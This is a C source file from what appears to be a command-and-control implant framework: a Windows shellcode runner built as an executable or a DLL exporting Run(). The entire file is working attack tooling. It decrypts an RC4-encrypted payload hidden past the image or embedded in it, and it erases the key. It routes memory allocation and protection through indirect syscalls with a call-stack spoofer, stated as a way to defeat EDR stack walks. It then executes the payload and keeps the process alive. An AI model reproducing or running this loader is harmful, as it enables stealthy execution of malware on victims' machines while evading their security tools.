/*
 * In-process shellcode runner. Selected with --inject self and built as a
 * plain executable (console main) or a DLL exporting Run(): no staged DLL, no
 * reflective mapping, and no injection into another process.
 *
 * "No injection" is not "no evasion". This container issues the same NT
 * syscalls as the injected loader, so it carries the same ntsys indirect-
 * syscall layer, and with NTSYS_SMW the same SilentMoonwalk desync spoofer:
 * the allocation, protection, mapping, and close calls below run through the
 * shared resolver instead of the imported kernel32 wrappers.
 *
 * The shellcode is RC4-encrypted at rest and appended to the executable past
 * SizeOfImage, so the mapped sections carry no payload blob; a DLL container
 * that may be mapped from memory embeds the ciphertext instead. This file
 * reads whichever the build produced, decrypts it, stages it in a private
 * allocation or a file-backed section view, marks it executable, and calls the
 * entry. The process stays resident after the call so a payload that returns
 * from its first thread cannot be torn down by the host exiting.
 */
#include <windows.h>
#include <winsock2.h>

#include <stddef.h>
#include <stdint.h>
#include <stdlib.h>
#include <string.h>

#include "api.h"
#include "config.h"
#include "ntsys.h"
#include "pico_container.h"
#include "stage_data.h"
#include "util/rc4.h"
#include "winapi.h"
#ifndef STAGED_PAYLOAD_EMBEDDED
#include "overlay_read.h"
#endif

#if !defined(SELF_LOAD) || !defined(STAGED_LOADER_SELF)
#error "selfload.c requires SELF_LOAD and STAGED_LOADER_SELF"
#endif

extern const unsigned char staged_loader_key_start[];
extern const unsigned char staged_loader_key_end[];

/* erase_bytes zeroes embedded image data even when the page is read-only. */
static void erase_bytes(const void *ptr, size_t len) {
  SYSTEM_INFO si;
  uintptr_t addr;
  uintptr_t start;
  uintptr_t end;
  DWORD page;
  DWORD old = 0;

  if (ptr == NULL || len == 0) {
    return;
  }
  GetSystemInfo(&si);
  page = si.dwPageSize != 0 ? si.dwPageSize : 4096u;
  addr = (uintptr_t)ptr;
  if (len > UINTPTR_MAX - addr) {
    return;
  }
  start = addr & ~((uintptr_t)page - 1);
  end = (addr + len + (uintptr_t)page - 1) & ~((uintptr_t)page - 1);
  if (!VirtualProtect((void *)start, (SIZE_T)(end - start), PAGE_READWRITE,
                      &old)) {
    return;
  }
  SecureZeroMemory((void *)ptr, len);
  (void)VirtualProtect((void *)start, (SIZE_T)(end - start), old, &old);
}

/* self_alloc commits RW memory in this process. It prefers the indirect
 * syscall layer so the allocation is not an imported VirtualAlloc call site,
 * and with NTSYS_SMW the syscall is issued through the desync spoofer, so an
 * EDR stack walk sees a kernelbase thread root instead of this image. The
 * Win32 path is a fallback for a host where the gadget or spoofer setup
 * fails. */
static void *self_alloc(size_t size) {
#if NTSYS_HAVE
  if (ntsys_ready()) {
    void *base = NULL;
    SIZE_T region = size;
    if (ntsys_alloc_rw(GetCurrentProcess(), &base, &region)) {
      return base;
    }
  }
#endif
  return c2_win_alloc(NULL, size, PAGE_READWRITE);
}

/* self_protect_rx makes the staged blob executable. Same routing as
 * self_alloc: indirect syscall first, Win32 fallback. */
static int self_protect_rx(void *base, size_t size) {
#if NTSYS_HAVE
  if (ntsys_ready()) {
    void *addr = base;
    SIZE_T region = size;
    if (ntsys_protect_rx(GetCurrentProcess(), &addr, &region)) {
      return 1;
    }
  }
#endif
  {
    DWORD old = 0;
    return VirtualProtect(base, size, PAGE_EXECUTE_READ, &old) != 0;
  }
}

#if defined(_WIN64)
static void *self_prepare_pico(const unsigned char *blob, size_t blob_len,
                               const pico_header *pico,
                               size_t *code_alloc_out) {
  SYSTEM_INFO si;
  pico_import_ops ops;
  void *image;
  uint8_t *data;
  size_t page;
  size_t code_len;
  size_t code_alloc;
  size_t data_len;
  size_t total;

  if (wl_pico_import_ops(&ops) != 0)
    return NULL;
  GetSystemInfo(&si);
  page = si.dwPageSize != 0 ? (size_t)si.dwPageSize : 4096u;
  code_len = (size_t)pico->code_length;
  if (code_len > SIZE_MAX - (page - 1))
    return NULL;
  code_alloc = ((code_len + page - 1) / page) * page;
  data_len = pico->data_length > 0 ? (size_t)pico->data_length : 1;
  if (code_alloc == 0 || code_alloc > SIZE_MAX - data_len)
    return NULL;
  total = code_alloc + data_len;
  image = self_alloc(total);
  if (image == NULL)
    return NULL;
  SecureZeroMemory(image, total);
  data = (uint8_t *)image + code_alloc;
  if (pico_container_apply(blob, blob_len, (uint8_t *)image, code_len, data,
                           (size_t)pico->data_length, &ops) != 0) {
    c2_win_free(image);
    return NULL;
  }
  *code_alloc_out = code_alloc;
  return image;
}

#endif

static int run_payload(void) {
  const size_t key_len =
      (size_t)(staged_loader_key_end - staged_loader_key_start);
  unsigned char *cipher = NULL;
  size_t cipher_len = 0;
  unsigned char *plain = NULL;
  size_t plain_len = 0;
  void *image = NULL;

#ifdef STAGED_PAYLOAD_EMBEDDED
  cipher = (unsigned char *)staged_loader_payload_start;
  cipher_len =
      (size_t)(staged_loader_payload_end - staged_loader_payload_start);
#else
  if (overlay_read_payload(&cipher, &cipher_len) != 0) {
    erase_bytes(staged_loader_key_start, key_len);
    return 1;
  }
#endif
  if (rc4_decrypt_alloc(cipher, cipher_len, staged_loader_key_start, key_len,
                        &plain, &plain_len) != 0) {
#ifdef STAGED_PAYLOAD_EMBEDDED
    erase_bytes(cipher, cipher_len);
#else
    SecureZeroMemory(cipher, cipher_len);
    c2_win_free(cipher);
#endif
    erase_bytes(staged_loader_key_start, key_len);
    return 1;
  }
  /* The plaintext copy exists; the ciphertext and key are no longer needed. */
#ifdef STAGED_PAYLOAD_EMBEDDED
  erase_bytes(cipher, cipher_len);
#else
  SecureZeroMemory(cipher, cipher_len);
  c2_win_free(cipher);
#endif
  erase_bytes(staged_loader_key_start, key_len);
#if defined(_WIN64)
  {
    pico_header pico;
    const int is_pico = pico_container_parse(plain, plain_len, &pico);
    if (!is_pico && pico_container_looks_like(plain, plain_len)) {
      SecureZeroMemory(plain, plain_len);
      free(plain);
      return 1;
    }
    if (is_pico) {
      size_t code_alloc = 0;
      image = self_prepare_pico(plain, plain_len, &pico, &code_alloc);
      SecureZeroMemory(plain, plain_len);
      free(plain);
      if (image == NULL) {
        return 1;
      }
      if (!self_protect_rx(image, code_alloc)) {
        c2_win_free(image);
        return 1;
      }
      FlushInstructionCache(GetCurrentProcess(), image,
                            (size_t)pico.code_length);
      ((void(WINAPI *)(void *))((uint8_t *)image + pico.entry_address))(NULL);
      Sleep(INFINITE);
      return 0;
    }
  }
#endif
  image = self_alloc(plain_len);
  if (image == NULL) {
    SecureZeroMemory(plain, plain_len);
    free(plain);
    return 1;
  }
  memcpy(image, plain, plain_len);
  SecureZeroMemory(plain, plain_len);
  free(plain);

  if (!self_protect_rx(image, plain_len)) {
    c2_win_free(image);
    return 1;
  }
  FlushInstructionCache(GetCurrentProcess(), image, plain_len);

  ((void(WINAPI *)(void *))image)(NULL);
  Sleep(INFINITE);
  return 0;
}

#ifndef SELF_DLL
int main(void) {
  if (c2_win_api_init() != 0)
    return 1;
  return run_payload();
}
#else
/* DLL container: the same in-process path, entered through the exported Run()
 * that the module's dll format documents. A host that LoadLibrary/maps the
 * image and calls Run runs the payload without a stage DLL or a child
 * process. Run does not return on success: the payload parks the thread. */
__declspec(dllexport) int __cdecl Run(void) {
  if (c2_win_api_init() != 0)
    return 1;
  return run_payload();
}
#endif
